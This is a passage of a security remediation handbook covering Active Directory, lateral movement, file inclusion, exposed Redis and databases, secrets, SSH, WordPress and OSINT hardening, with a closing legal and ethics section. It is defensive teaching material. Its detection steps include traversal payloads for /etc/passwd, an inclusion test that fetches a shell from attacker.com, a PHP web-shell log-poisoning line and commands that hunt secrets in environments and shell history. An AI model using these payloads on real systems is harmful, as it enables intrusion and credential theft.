Active Directory (AD) is the authentication backbone of Windows enterprise environments. Attackers target AD for credential harvesting, pass-the-hash/pass-the-ticket attacks, Kerberoasting, DCSync, and domain escalation.

### Impact
AD compromise = full domain compromise. Every workstation, server, service, and user in the organisation is accessible.

### Detection
```powershell
# Check for accounts with no Kerberos pre-authentication (AS-REP roasting target)
Get-ADUser -Filter * -Properties DoesNotRequirePreAuth | Where-Object {$_.DoesNotRequirePreAuth -eq $true}

# Check for accounts with SPN set (Kerberoasting targets)
Get-ADUser -Filter {ServicePrincipalName -ne "$null"} -Properties ServicePrincipalName

# Check for stale accounts (not logged in 90+ days)
$cutoff = (Get-Date).AddDays(-90)
Get-ADUser -Filter {Enabled -eq $true -and LastLogonDate -lt $cutoff} -Properties LastLogonDate

# Check Domain Admin membership
Get-ADGroupMember "Domain Admins" | Select Name, SamAccountName

# Check SMB signing
nmap --script smb2-security-mode -p445 <subnet>
```

### Remediation

**SMB signing — enforce on all systems:**
```powershell
# Via Group Policy:
# Computer Configuration → Windows Settings → Security Settings →
# Local Policies → Security Options →
# "Microsoft network server: Digitally sign communications (always)" = Enabled
# "Microsoft network client: Digitally sign communications (always)" = Enabled

# Registry equivalent:
Set-ItemProperty -Path "HKLM:\SYSTEM\CurrentControlSet\Services\LanmanServer\Parameters" -Name "RequireSecuritySignature" -Value 1
Set-ItemProperty -Path "HKLM:\SYSTEM\CurrentControlSet\Services\LanmanWorkstation\Parameters" -Name "RequireSecuritySignature" -Value 1
```

**Disable LLMNR and NetBIOS (prevent relay attacks):**
```powershell
# Disable LLMNR via Group Policy:
# Computer Configuration → Administrative Templates → Network → DNS Client
# "Turn off multicast name resolution" = Enabled

# Disable NetBIOS over TCP/IP on all adapters:
$adapters = Get-WmiObject Win32_NetworkAdapterConfiguration
foreach ($adapter in $adapters) {
    $adapter.SetTcpipNetbios(2)  # 2 = disable NetBIOS
}
```

**Kerberoasting prevention:**
```powershell
# Set long, complex passwords (25+ chars) on all service accounts with SPNs
# Or migrate service accounts to gMSA (Group Managed Service Accounts):
New-ADServiceAccount -Name "svc-webapp" -DNSHostName "webapp.domain.com" -PrincipalsAllowedToRetrieveManagedPassword "Domain Computers"
# gMSA passwords are 240 chars, automatically rotated
```

**AS-REP roasting prevention:**
```powershell
# Enable Kerberos pre-authentication on all user accounts
Get-ADUser -Filter {DoesNotRequirePreAuth -eq $true} | Set-ADUser -KerberosEncryptionType AES256
# Force pre-auth:
Set-ADUser -Identity username -DoesNotRequirePreAuth $false
```

**Tiered administration model:**
```
Tier 0: Domain Controllers, AD itself — admin accounts ONLY used here, never on lower tiers
Tier 1: Server admins — separate accounts, never log into Tier 0 or Tier 2
Tier 2: Workstation admins — separate accounts, never log into Tier 0 or Tier 1
Never log into a lower-trust system with a higher-trust account.
```

**DCSync prevention (limit replication rights):**
```powershell
# Check who has DCSync rights (Replicating Directory Changes All)
# Use BloodHound to identify, then remove:
Remove-ADPermission -Identity "DC=domain,DC=com" -User "SuspiciousAccount" -AccessRights "DS-Replication-Get-Changes-All"
```

**Protected Users security group — add all privileged accounts:**
```powershell
# Protected Users: disables NTLM, enforces Kerberos, no delegation, no caching
Add-ADGroupMember -Identity "Protected Users" -Members "Admin1","Admin2","svc-critical"
```

### Verification
```powershell
# SMB signing confirmed
nmap --script smb2-security-mode -p445 <subnet> | grep "signing"
# Should show: "message signing enabled and required"

# LLMNR disabled
Get-ItemProperty "HKLM:\SOFTWARE\Policies\Microsoft\Windows NT\DNSClient" -Name "EnableMulticast"
# Should return 0

# No AS-REP roastable accounts
Get-ADUser -Filter {DoesNotRequirePreAuth -eq $true} | Measure-Object
# Should return Count = 0
```

### Tools
- **BloodHound** — AD attack path visualisation
- **CrackMapExec** — SMB/AD audit
- **Impacket** — test for DCSync, AS-REP, Kerberoast from Linux
- **Microsoft Security Compliance Toolkit** — baseline GPO templates

---

## 50. Lateral Movement Prevention

### What it is
After initial access, attackers move through the network to reach higher-value targets. Common techniques: pass-the-hash, pass-the-ticket, over-pass-the-hash, remote service execution (PsExec, WMI, WinRM), and credential reuse.

### Impact
Single host compromise becomes full network compromise. Ransomware operators use lateral movement to reach all hosts before detonation.

### Detection
```bash
# Network: identify flat networks (every host can reach every other host)
nmap -sn <subnet> --open  # all-to-all connectivity = flat network

# Windows event logs: look for
# Event ID 4624 (Logon) with LogonType 3 (network) from unexpected sources
# Event ID 4648 (explicit credential use)
# Event ID 4768/4769 (Kerberos TGT/service ticket requests)

# Unusual WMI/WinRM activity
Get-WinEvent -FilterHashtable @{LogName='Security'; Id=4624} | Where-Object {$_.Message -match "LogonType.*3"}
```

### Remediation

**Network segmentation — the primary defence:**
```
Segmentation model:
  VLAN 10 — Workstations
  VLAN 20 — Servers (production)
  VLAN 30 — Management (admin access only)
  VLAN 40 — Domain Controllers (isolated — only management VLAN can reach)
  VLAN 50 — DMZ (internet-facing only)

Firewall rules: default DENY between VLANs.
Explicit ALLOW only for documented business requirements.
```

**Disable unnecessary remote management protocols:**
```powershell
# Disable WinRM on non-admin workstations
Disable-PSRemoting -Force
Stop-Service WinRM
Set-Service WinRM -StartupType Disabled

# Restrict WMI access
# Via Group Policy: only Domain Admins should have remote WMI access
# Computer Configuration → Windows Settings → Security Settings →
# Windows Firewall → disable WMI-In rules for workstations
```

**Pass-the-hash mitigation:**
```powershell
# Enable LocalAccountTokenFilterPolicy restriction (blocks remote use of local admin)
Set-ItemProperty -Path "HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System" -Name "LocalAccountTokenFilterPolicy" -Value 0

# Unique local admin passwords on every host — use LAPS (Local Administrator Password Solution):
# Install LAPS on all machines
# LAPS generates unique 14-char+ password per host, stores in AD
# Eliminates lateral movement via shared local admin password
```

**Restrict NTLM (force Kerberos):**
```powershell
# Via Group Policy:
# Computer Configuration → Windows Settings → Security Settings → Local Policies → Security Options
# "Network security: Restrict NTLM: NTLM authentication in this domain" = Deny all
# (Test in audit mode first — some legacy applications require NTLM)
Set-ItemProperty -Path "HKLM:\SYSTEM\CurrentControlSet\Control\Lsa" -Name "RestrictSendingNTLMTraffic" -Value 2
```

**Credential Guard (Windows 10/11 Enterprise):**
```powershell
# Isolates LSASS credentials in Hyper-V VBS — prevents pass-the-hash/ticket from LSASS
# Enable via Group Policy:
# Computer Configuration → Administrative Templates → System → Device Guard
# "Turn On Virtualization Based Security" = Enabled
# With Secure Boot + DMA Protection
```

### Verification
```bash
# Test: attempt lateral movement with known credential
# From workstation A, attempt PsExec to workstation B — should be blocked by firewall rule
# From workstation A, attempt net use to workstation C ADMIN$ — should fail (LAPS unique passwords)

# Confirm VLAN isolation
ping <server-VLAN-IP> from <workstation-VLAN> — should time out (firewall blocks)
```

### Tools
- **PingCastle** — AD and network security assessment
- **LAPS** — Microsoft Local Administrator Password Solution
- **Zeek/Suricata** — network traffic anomaly detection
- **Velociraptor** — endpoint visibility for lateral movement detection

---

## 51. File Inclusion (LFI/RFI)

### What it is
**Local File Inclusion (LFI):** application includes files from the local filesystem based on user input. Attacker manipulates the path to read sensitive files (`/etc/passwd`) or execute code.

**Remote File Inclusion (RFI):** application includes files from a remote URL. Attacker controls the URL and serves malicious PHP/code for the server to execute.

### Impact
LFI: sensitive file disclosure, log poisoning → code execution. RFI: direct remote code execution.

### Detection
```bash
# Test LFI
curl "https://target.com/page?file=../../../etc/passwd"
curl "https://target.com/page?lang=../../../etc/passwd%00"  # null byte bypass
curl "https://target.com/page?template=....//....//etc/passwd"  # double-dot bypass

# Test RFI (requires allow_url_include=On in PHP)
curl "https://target.com/page?file=http://attacker.com/shell.txt"

# PHP log poisoning via LFI (if /var/log/apache2/access.log readable)
# 1. Inject PHP into User-Agent
curl -A "<?php system(\$_GET['cmd']); ?>" https://target.com/
# 2. Include the log file
curl "https://target.com/page?file=../../../var/log/apache2/access.log&cmd=id"
```

### Remediation

**PHP — the primary LFI/RFI language:**
```php
// NEVER pass user input directly to include/require
// BAD:
$page = $_GET['page'];
include($page . ".php");

// GOOD: whitelist approach
$allowed_pages = ['home', 'about', 'contact', 'products'];
$page = $_GET['page'];
if (!in_array($page, $allowed_pages)) {
    $page = 'home';
}
include("pages/{$page}.php");
```

**Disable RFI in PHP configuration:**
```ini
; /etc/php/8.x/apache2/php.ini or /etc/php/8.x/fpm/php.ini
allow_url_include = Off   ; disables RFI — most important setting
allow_url_fopen = Off     ; disables remote URL opens (also blocks ssrf via file_get_contents)
```

**Path validation function:**
```php
function safe_include(string $page, string $base_dir = '/var/www/html/pages/'): void {
    // Resolve the full path
    $realpath = realpath($base_dir . $page . '.php');

    // Ensure path starts with base_dir (no directory traversal)
    if ($realpath === false || strpos($realpath, $base_dir) !== 0) {
        http_response_code(403);
        die('Invalid page');
    }

    include $realpath;
}
```

**Web server: restrict access to sensitive files:**
```nginx
# nginx — block access to sensitive system paths
location ~* (\.log|\.ini|\.conf|\.bak|\.sql)$ {
    deny all;
    return 404;
}

# Block path traversal attempts at server level
if ($request_uri ~* "\.\.") {
    return 403;
}
```

```apache
# Apache — block traversal
<Directory /var/www/html>
    Options -Indexes -FollowSymLinks
    AllowOverride None
    Require all granted
</Directory>

# Block access to sensitive extensions
<FilesMatch "\.(log|ini|conf|bak|sql|env)$">
    Require all denied
</FilesMatch>
```

**Log poisoning prevention:**
```bash
# Remove web server read access to its own logs
chmod 640 /var/log/apache2/access.log
chown root:adm /var/log/apache2/access.log
# www-data should not be in the adm group

# Or use syslog/journald for web server logs — separate from webroot entirely
```

**Python/Node/other languages — same whitelist pattern:**
```python
# Python
import os

ALLOWED_TEMPLATES = {'home', 'about', 'contact'}
BASE_DIR = '/app/templates/'

def safe_render(template_name: str) -> str:
    if template_name not in ALLOWED_TEMPLATES:
        return render_template('404.html'), 404
    # No user input reaches the filesystem path
    return render_template(f'{template_name}.html')
```

### Verification
```bash
# After fix: LFI attempts should return 403 or redirect to safe default
curl "https://target.com/page?file=../../../etc/passwd"
# Expected: 403 Forbidden or redirect to homepage

# PHP config verified
php -r "echo ini_get('allow_url_include');"
# Expected: empty (off)

# Path traversal at server level
curl "https://target.com/..%2F..%2Fetc%2Fpasswd"
# Expected: 403 from server before application is reached
```

### Tools
- **LFISuite** — automated LFI testing
- **fimap** — file inclusion detection
- **php.ini security checker** — `php -r "phpinfo();" | grep allow_url`

---

## 52. Redis and Exposed Internal Services

### What it is
Redis, Elasticsearch, MongoDB, and similar data services are frequently exposed to the internet or to network segments they should not reach. Redis with no authentication gives an attacker filesystem write access and code execution in under 30 seconds (e.g., SSH key write via Redis CONFIG SET).

### Impact
Unauthenticated Redis → write SSH authorized keys → root shell. Unauthenticated Elasticsearch → full database read. Unauthenticated MongoDB → full database read/write.

### Detection
```bash
# Redis: check if it's accessible without auth
redis-cli -h <host> ping
# PONG = unauthenticated access — critical finding

# Check if Redis has a password set
redis-cli -h <host> config get requirepass
# Empty = no password

# Elasticsearch: check for unauthenticated access
curl http://<host>:9200/_cat/indices?v
# If it returns index list without auth = critical

# MongoDB: check for unauthenticated access
mongosh --host <host> --port 27017 --eval "db.adminCommand('listDatabases')"
# If it returns databases without auth = critical

# Port scan for exposed internal services
nmap -sV -p 6379,9200,27017,5432,3306,11211,2379 <target>
```

### Remediation — Redis

```bash
# 1. Bind to localhost only (most important)
# /etc/redis/redis.conf
bind 127.0.0.1 ::1
# Do NOT bind to 0.0.0.0

# 2. Require authentication
requirepass "$(openssl rand -base64 32)"  # generate a strong password
# Save the password somewhere secure — it's needed by your application

# 3. Disable dangerous commands (prevent CONFIG SET / SLAVEOF abuse)
rename-command CONFIG ""
rename-command DEBUG ""
rename-command SLAVEOF ""
rename-command REPLICAOF ""
rename-command FLUSHALL ""
rename-command FLUSHDB ""

# 4. Run as non-root user (Redis should never run as root)
# Create dedicated user:
useradd --system --no-create-home --shell /bin/false redis
# In systemd service: User=redis
```

```bash
# 5. Firewall: block Redis port from all external access
ufw deny from any to any port 6379
# Only allow the application server:
ufw allow from 10.0.1.5 to any port 6379

# 6. Verify fix
redis-cli -h <host> ping
# Expected: (error) NOAUTH Authentication required
```

```python
# Application code: connect with auth
import redis
r = redis.Redis(
    host='127.0.0.1',
    port=6379,
    password=os.environ['REDIS_PASSWORD'],  # never hardcode
    ssl=True,             # use TLS in production
    ssl_certfile='client.crt',
    ssl_keyfile='client.key',
    ssl_ca_certs='ca.crt'
)
```

### Remediation — Elasticsearch

```yaml
# elasticsearch.yml
network.host: 127.0.0.1  # bind localhost only
xpack.security.enabled: true  # enable auth (X-Pack)
xpack.security.transport.ssl.enabled: true
```

```bash
# Set passwords after enabling security
bin/elasticsearch-setup-passwords auto
# Store generated passwords in a secrets manager
```

### Remediation — MongoDB

```yaml
# mongod.conf
net:
  bindIp: 127.0.0.1  # localhost only
  tls:
    mode: requireTLS
    certificateKeyFile: /etc/mongodb/server.pem
    CAFile: /etc/mongodb/ca.pem

security:
  authorization: enabled  # require auth
```

```bash
# Create admin user before enabling auth
mongosh --eval "
db.getSiblingDB('admin').createUser({
  user: 'admin',
  pwd: '$(openssl rand -base64 32)',
  roles: [{ role: 'root', db: 'admin' }]
})
"
```

### General Rule: Internal Services Should Never Be Internet-Accessible
```bash
# Audit what's listening on public interfaces:
ss -tlnp | grep -v 127.0.0.1 | grep -v "::1"

# Services that should ONLY bind to localhost or internal network:
# Redis: 6379
# Elasticsearch: 9200, 9300
# MongoDB: 27017
# Memcached: 11211
# etcd: 2379, 2380
# MySQL/Postgres: 3306/5432 (only if no SSH tunnel available)
# Any internal admin/debug port
```

### Tools
- **redis-cli** — direct Redis audit
- **nmap** — service discovery
- **Shodan** — check if your services are publicly visible
- **trivy** — container image scanning (also detects Redis config issues in image)

---

## 53. Credential Storage and Secrets Management

### What it is
After gaining initial access, attackers look for credentials in predictable locations: environment variables, `.env` files, bash history, config files, and database connection strings. These are the locations you need to audit and harden.

### Detection — What Attackers Look For
```bash
# Environment variables (common credential dump)
env | grep -i "pass\|secret\|key\|token\|api\|db_\|database"

# .env files in web roots
find /var/www /opt /app -name ".env" -o -name "*.env" 2>/dev/null

# Bash history
cat ~/.bash_history | grep -i "pass\|secret\|mysql\|redis\|psql"

# Config files with credentials
find / -name "*.conf" -o -name "*.config" -o -name "*.yml" -o -name "*.yaml" 2>/dev/null \
  | xargs grep -l "password\|secret\|api_key" 2>/dev/null

# Hardcoded credentials in code
grep -r "password\s*=\s*['\"]" /var/www/ --include="*.php" --include="*.py" --include="*.js"
```

### Remediation

**Environment variables — the correct pattern:**
```bash
# .env file: NEVER commit, NEVER in webroot
# Location: outside webroot, permissions 600
# /etc/app/.env
chmod 600 /etc/app/.env
chown appuser:appuser /etc/app/.env
# NOT: /var/www/html/.env (inside webroot)

# .gitignore must contain:
echo ".env" >> .gitignore
echo "*.env" >> .gitignore
echo "config/secrets*" >> .gitignore
```

**Secrets manager — production standard:**
```bash
# AWS Secrets Manager
aws secretsmanager create-secret --name prod/db/password --secret-string "$(openssl rand -base64 32)"

# HashiCorp Vault (self-hosted)
vault kv put secret/app db_password="$(openssl rand -base64 32)"
vault kv get secret/app

# At runtime: application retrieves secret from vault, not from env file
# Secret is never written to disk or environment
```

**Bash history — clear and disable for service accounts:**
```bash
# For service/deploy accounts: disable history
echo "HISTFILE=/dev/null" >> /home/deployuser/.bashrc
echo "HISTSIZE=0" >> /home/deployuser/.bashrc

# For interactive admin accounts: ensure history isn't stored in plaintext indefinitely
# Set max history size
echo "HISTSIZE=500" >> ~/.bashrc
echo "HISTFILESIZE=1000" >> ~/.bashrc
```

**Database connection strings:**
```python
# BAD — hardcoded in source
DATABASE_URL = "postgresql://admin:supersecret@db.internal/app"

# GOOD — from environment variable populated by secrets manager at runtime
import os
DATABASE_URL = os.environ['DATABASE_URL']  # injected by orchestrator, never in code
```

**Audit credentials in running process environment:**
```bash
# Check what's visible in /proc (any user can read their own process env)
# Root can read all — ensure service account processes don't expose secrets unnecessarily
cat /proc/$(pgrep -f 'gunicorn|uwsgi|node')/environ | tr '\0' '\n' | grep -i "pass\|secret"
# If secrets appear here: migrate to runtime secrets injection or vault
```

### Tools
- **truffleHog** — scan git repos for secrets
- **detect-secrets** — pre-commit hook for credential detection
- **HashiCorp Vault** — secrets management
- **GitGuardian** — automated secrets leak monitoring

---

## 54. SSH Hardening (Dedicated)

### What it is
Weak SSH configurations (password auth, root login, weak algorithms) are one of the most common ways attackers maintain persistence. Section 43 of this handbook includes brief SSH hardening; this section is the complete reference.

### Detection
```bash
# Scan SSH configuration
nmap -p 22 --script ssh-auth-methods <target>
# Shows: publickey, password — "password" is a risk

# Check accepted algorithms
nmap -p 22 --script ssh2-enum-algos <target>
# Look for weak algorithms: diffie-hellman-group1-sha1, arcfour, des, 3des

# Test for root login
ssh root@<target>  # should return "Permission denied (publickey)" not a password prompt

# Test for password auth
ssh -o PubkeyAuthentication=no user@<target>
# Should return: "Permission denied (publickey)" not a password prompt
```

### Remediation

**Complete `/etc/ssh/sshd_config` hardened baseline:**
```bash
# Protocol and addressing
Protocol 2
AddressFamily inet   # IPv4 only if IPv6 not needed

# Authentication
PermitRootLogin no
PasswordAuthentication no
PubkeyAuthentication yes
AuthorizedKeysFile .ssh/authorized_keys
PermitEmptyPasswords no
ChallengeResponseAuthentication no
UsePAM yes
AuthenticationMethods publickey  # key only — no password fallback

# Access control
AllowUsers deploy admin  # whitelist — only these users can SSH
MaxAuthTries 3
MaxSessions 5
LoginGraceTime 30

# Session
X11Forwarding no
AllowAgentForwarding no
AllowTcpForwarding no  # disable if no port forwarding needed
PrintLastLog yes
TCPKeepAlive yes
ClientAliveInterval 300
ClientAliveCountMax 2

# Ciphers — remove weak algorithms
Ciphers chacha20-poly1305@openssh.com,aes256-gcm@openssh.com,aes128-gcm@openssh.com,aes256-ctr
MACs hmac-sha2-512-etm@openssh.com,hmac-sha2-256-etm@openssh.com
KexAlgorithms curve25519-sha256,curve25519-sha256@libssh.org,diffie-hellman-group16-sha512

# Logging
LogLevel VERBOSE
SyslogFacility AUTH
```

```bash
# Apply and verify
sshd -t  # test config before restarting
systemctl restart sshd

# Verify password auth is disabled
ssh -o PasswordAuthentication=yes -o PubkeyAuthentication=no user@localhost
# Expected: "Permission denied (publickey)"

# Verify root login is disabled
ssh root@localhost
# Expected: "Permission denied (publickey)" — root should not appear as valid user
```

**Key management:**
```bash
# Use Ed25519 keys (stronger than RSA 2048)
ssh-keygen -t ed25519 -C "deploy@hostname" -f ~/.ssh/id_ed25519

# Add to authorized_keys on target
ssh-copy-id -i ~/.ssh/id_ed25519.pub user@target

# Restrict key to specific commands (for automated/service accounts):
# In authorized_keys:
command="/usr/local/bin/deploy.sh",no-port-forwarding,no-X11-forwarding,no-agent-forwarding \
  ssh-ed25519 AAAA... deploy-bot@ci

# Rotate keys: remove old keys from authorized_keys
ssh-keygen -R <host>  # remove from known_hosts after rotation
```

**Fail2ban — block brute force:**
```bash
apt install fail2ban

# /etc/fail2ban/jail.local
[sshd]
enabled = true
port = ssh
logpath = /var/log/auth.log
maxretry = 3
bantime = 3600  # 1 hour ban
findtime = 600  # within 10 minutes

systemctl enable fail2ban
systemctl start fail2ban

# Verify it's working
fail2ban-client status sshd
```

### Verification
```bash
# Full SSH audit with ssh-audit
ssh-audit <host>
# Should show: no weak algorithms, no password auth, no root login

# Confirm cipher restriction
nmap -p22 --script ssh2-enum-algos <target> | grep -E "arcfour|3des|diffie-hellman-group1"
# Expected: no results (these algorithms are removed)
```

### Tools
- **ssh-audit** — comprehensive SSH configuration auditor
- **fail2ban** — SSH brute force protection
- **nmap ssh scripts** — `ssh-auth-methods`, `ssh2-enum-algos`

---

## 55. WordPress / CMS Hardening

### What it is
WordPress and similar CMS platforms (Drupal, Joomla) are high-value targets due to plugin vulnerabilities, outdated core, user enumeration, and exposed XML-RPC. A WordPress site with an outdated plugin is one of the most common real-world entry points.

### Impact
Outdated plugin/theme → remote code execution. Weak admin credentials + XML-RPC → account takeover. User enumeration → targeted brute force.

### Detection
```bash
# WPScan — comprehensive WordPress audit
wpscan --url https://target.com --enumerate p,t,u --plugins-detection aggressive

# Manual: check WordPress version disclosure
curl -s https://target.com/readme.html | grep -i "version"
curl -s https://target.com/wp-includes/version.php  # should be blocked

# Check XML-RPC exposure
curl -X POST https://target.com/xmlrpc.php -d '<?xml version="1.0"?><methodCall><methodName>system.listMethods</methodName></methodCall>'
# If it returns methods: XML-RPC is enabled

# User enumeration via /?author=1
curl -I https://target.com/?author=1  # redirects to /author/admin — reveals username
```

### Remediation

**Update WordPress core, plugins, and themes:**
```bash
# Via WP-CLI (command line)
wp core update
wp plugin update --all
wp theme update --all

# Enable auto-updates for security releases:
wp config set WP_AUTO_UPDATE_CORE minor  # auto-update minor/security releases
# In wp-config.php:
define('WP_AUTO_UPDATE_CORE', 'minor');
```

**Disable XML-RPC (if not needed):**
```php
// In functions.php or a security plugin:
add_filter('xmlrpc_enabled', '__return_false');
```

```nginx
# Or at the web server level (preferred):
location = /xmlrpc.php {
    deny all;
    return 404;
}
```

**Prevent user enumeration:**
```php
// In functions.php — remove author query redirect
function disable_author_archive() {
    if (isset($_GET['author'])) {
        wp_redirect(home_url(), 301);
        exit;
    }
}
add_action('template_redirect', 'disable_author_archive');

// Also block REST API user enumeration:
function restrict_rest_api_users($endpoints) {
    if (isset($endpoints['/wp/v2/users'])) {
        unset($endpoints['/wp/v2/users']);
    }
    return $endpoints;
}
add_filter('rest_endpoints', 'restrict_rest_api_users');
```

**Protect wp-config.php and sensitive files:**
```nginx
# Block direct access to wp-config.php and .htaccess
location ~* (wp-config\.php|\.htaccess|\.git|readme\.html|license\.txt) {
    deny all;
    return 404;
}
```

**Harden wp-login.php:**
```nginx
# Rate limit login page
location = /wp-login.php {
    limit_req zone=login burst=5 nodelay;
    include fastcgi_params;
    fastcgi_pass unix:/run/php/php8.1-fpm.sock;
}
```

```php
// Enable two-factor authentication — use a plugin:
// Wordfence, Google Authenticator, or WP 2FA
// Enforce for all admin accounts

// Enforce strong passwords — in wp-config.php:
define('FORCE_SSL_ADMIN', true);
```

**Remove version disclosure:**
```php
// In functions.php:
remove_action('wp_head', 'wp_generator');
add_filter('the_generator', '__return_empty_string');
```

**Disable file editing from admin panel:**
```php
// wp-config.php — prevent plugin/theme editing from Dashboard
define('DISALLOW_FILE_EDIT', true);
define('DISALLOW_FILE_MODS', true);  // also prevents plugin/theme installs
```

**Drupal / Joomla equivalents:**
```bash
# Drupal: apply security advisories from drupal.org/security
drush pm:update --security-only

# Joomla: apply updates from admin → Joomla Update
# Disable unused extensions: Admin → Extensions → Manage → Disable/Uninstall

# Both: set directory permissions
find /var/www/html -type f -exec chmod 644 {} \;
find /var/www/html -type d -exec chmod 755 {} \;
chmod 600 /var/www/html/configuration.php  # Joomla config
chmod 400 /var/www/html/sites/default/settings.php  # Drupal config
```

### Verification
```bash
# WPScan after hardening — should show no critical findings
wpscan --url https://target.com --enumerate p,t,u

# XML-RPC blocked
curl -X POST https://target.com/xmlrpc.php
# Expected: 404

# User enumeration blocked
curl -I "https://target.com/?author=1"
# Expected: 301 to homepage (no username in redirect)

# Version not disclosed
curl -s https://target.com/readme.html
# Expected: 404
```

### Tools
- **WPScan** — WordPress vulnerability scanner
- **WP-CLI** — WordPress command-line management
- **Wordfence** — WordPress WAF + security plugin
- **Drupalgeddon scanner** — Drupal vulnerability check

---

## 56. OSINT Footprint Reduction

### What it is
Social engineering and targeted attacks start with OSINT — attackers enumerate your employees, email formats, technologies, job listings, and infrastructure from public sources. Reducing your OSINT footprint doesn't prevent all attacks but removes reconnaissance advantages.

### Impact
Unreduced OSINT footprint accelerates credential spraying, spear phishing, and targeted physical SE. High-quality OSINT makes every subsequent attack stage faster and more convincing.

### Detection
```bash
# What an attacker can find — run this against your own organisation:

# Employee names + roles (LinkedIn scraping)
# theHarvester — email and name enumeration
theHarvester -d yourdomain.com -b all

# Technology stack disclosure
curl -s https://yourdomain.com | grep -i "powered by\|generator\|wordpress\|drupal"
wappalyzer https://yourdomain.com  # browser extension or API

# Job listings (technology disclosure)
# Attacker reads: "Experience with CrowdStrike Falcon and Splunk required"
# = now knows your EDR and SIEM platforms

# Email format enumeration (Hunter.io, Clearbit)
# Test: search hunter.io for your domain — what do they have?

# Subdomain enumeration
subfinder -d yourdomain.com -silent
amass enum -passive -d yourdomain.com
```

### Remediation

**Email format obfuscation:**
```
If your format is firstname.lastname@company.com and it's public knowledge:
→ Migrate to ID-based format: f.l12345@company.com
→ Or use role-based externally: hr@, info@, security@
→ Never publish personal emails in public job listings — use roles only
```

**LinkedIn / HR policies:**
```
Policy: Employees should not list specific internal tool names in public profiles.
BAD:  "Managing CrowdStrike Falcon deployment and Splunk SIEM"
GOOD: "Managing endpoint security and SIEM platforms"

Policy: Job listings should not name specific technologies in the "requirements" section.
BAD:  "Experience with Cisco ASA, Palo Alto, and CyberArk required"
GOOD: "Experience with enterprise firewall and PAM solutions required"
```

**Technology fingerprint removal:**
```bash
# Remove server headers that disclose technology
# nginx:
server_tokens off;  # removes nginx version from headers

# Apache:
ServerTokens Prod   # shows "Apache" only, not version
ServerSignature Off # removes from error pages

# Remove X-Powered-By (PHP, Express, etc.)
# PHP:
expose_php = Off  # in php.ini

# Express.js:
app.disable('x-powered-by');
```

**DNS records — review for excessive disclosure:**
```bash
# Check what your DNS records reveal
dig TXT yourdomain.com  # SPF reveals mail providers and IP ranges
dig MX yourdomain.com   # mail provider
dig _dmarc.yourdomain.com

# Review: do your DNS records reveal:
# - IP ranges that map to internal subnet structure?
# - Subdomain names that hint at internal tools (vpn.corp.com, ad.corp.com)?
# - Legacy subdomains pointing to dead services?
```

**WHOIS privacy:**
```
Enable WHOIS privacy on all domain registrations.
Registrant name/address should be company legal entity, not individual employee names.
```

**Exposed credential / data monitoring:**
```bash
# Monitor for leaked credentials (ongoing):
# Have I Been Pwned API: haveibeenpwned.com/API/v3
# DeHashed: dehashed.com (paid)
# GitGuardian: scans public GitHub for your domain's credentials

# GitHub dorking — check what your org's repos expose:
site:github.com "yourdomain.com" password
site:github.com "yourdomain.com" api_key
site:github.com org:YourOrg .env
```

### Verification
```
Run theHarvester against your domain quarterly.
Run Shodan/Censys against your IP ranges quarterly.
Check Hunter.io for your domain — file for removal if needed.
Test WhatIsMyIPAddress, Shodan, Censys for infrastructure exposure.
Confirm job listings don't name specific tools.
```

### Tools
- **theHarvester** — passive OSINT enumeration
- **Shodan** — exposed service discovery
- **SpiderFoot** — automated OSINT framework
- **GitGuardian** — credential leak monitoring
- **Hunter.io** — email enumeration (check your own exposure)

---

## 57. Responsible Use, Legal Scope, and Ethics

### The Dual-Use Problem

Remediation knowledge and attack knowledge are two sides of the same document. You cannot describe how to fix a SQL injection without understanding how it's exploited. You cannot document ransomware recovery without understanding how ransomware deploys. This handbook deliberately includes attack context for every remediation — because defenders who don't understand the attack cannot verify their fix actually works.

This creates a dual-use reality that practitioners must own consciously.

### Legal Framework

**Australia (Cybercrime Act 2001):**
- Unauthorised access, modification, or impairment of data is a criminal offence under Part 10.7 of the Criminal Code Act
- "Unauthorised" is the operative word — all techniques in this handbook require explicit written authorisation from the system owner
- Possession of exploit tooling is not inherently illegal; *use* against systems without authorisation is
- Disclosure of vulnerabilities to the public may be protected under Section 478.4 if done in good faith with reasonable grounds

**United States (CFAA — 18 U.S.C. § 1030):**
- The CFAA requires *knowing and intentional* unauthorised access — educational publication does not meet this threshold
- Penetration testers operating under signed scope agreements are explicitly outside CFAA liability
- State-level analogues exist (California Penal Code 502, etc.) — same principle applies: authorisation is the protection

**EU (NIS2 / GDPR intersection):**
- NIS2 mandates vulnerability disclosure to national CSIRTs; remediation documentation supports compliance
- GDPR breach response timelines (72-hour notification) are directly supported by the IR procedures in this handbook

**General principle across jurisdictions:** Documentation of known techniques for defensive purposes is legal. Using those techniques against systems you do not own or have authorisation to test is not.

### Authorisation Requirements

Before executing any technique in this handbook in a live environment:

1. **Written authorisation** — signed statement from system owner specifying scope, systems in scope, and permitted techniques
2. **Rules of engagement** — defined escalation path, stop conditions, and notification requirements
3. **Emergency contacts** — system owner contacts who can be reached immediately if testing causes unintended impact
4. **Out-of-scope systems** — explicitly documented what is NOT in scope; do not assume inclusion

No authorisation document = no testing. This is not optional.

### Ethical Framework

The security community operates on a principle of **responsible disclosure and proportional harm minimisation**:

1. **Disclose, don't exploit** — if you find a vulnerability in a third-party system you did not have authorisation to test, disclose it to the vendor. Do not exploit it.
2. **Minimum footprint** — during authorised testing, take only what you need to prove a finding. Do not exfiltrate real data, escalate beyond what's needed to prove the path, or pivot to out-of-scope systems.
3. **Report completely** — every finding, including those that reflect poorly on your own tooling or assumptions, goes in the report. A finding you don't report is a vulnerability that stays open.
4. **Fix, verify, close** — remediation without verification is not remediation. Every fix in this handbook requires a verification step. Do not mark a finding resolved until it is confirmed closed.
5. **Train, don't hoard** — security knowledge that stays inside one team's heads is a single point of failure. Document. Publish. Train.

### When Attacker Techniques Appear in This Document

This handbook includes attack commands, payload examples, and exploit chains — presented alongside their remediations. This is intentional and defensible:

- Every attack technique shown is publicly documented in CVE databases, OWASP, or public research
- The context in every case is defensive: "here is what the attack does, here is the fix, here is how to verify the fix works"
- Practitioners cannot verify a SQLi fix without running a SQLi payload. Practitioners cannot verify ransomware recovery without understanding the encryption chain

What this handbook does NOT include:
- Working zero-days (undisclosed, unpatched vulnerabilities)
- Malware source code designed for deployment
- Bypass techniques for specific named vendor security products
- Tools designed to automate mass exploitation

The line is: **documented, publicly known, defensively framed** vs **novel, weaponised, targeted**.

### Publisher Liability

This handbook is published for security professionals operating in authorised environments. Misuse — using techniques against systems without authorisation — is the sole responsibility of the user. The publisher accepts no liability for use outside authorised scope.

---
# Remediation Handbook — Addendum: Malware & Incident Response
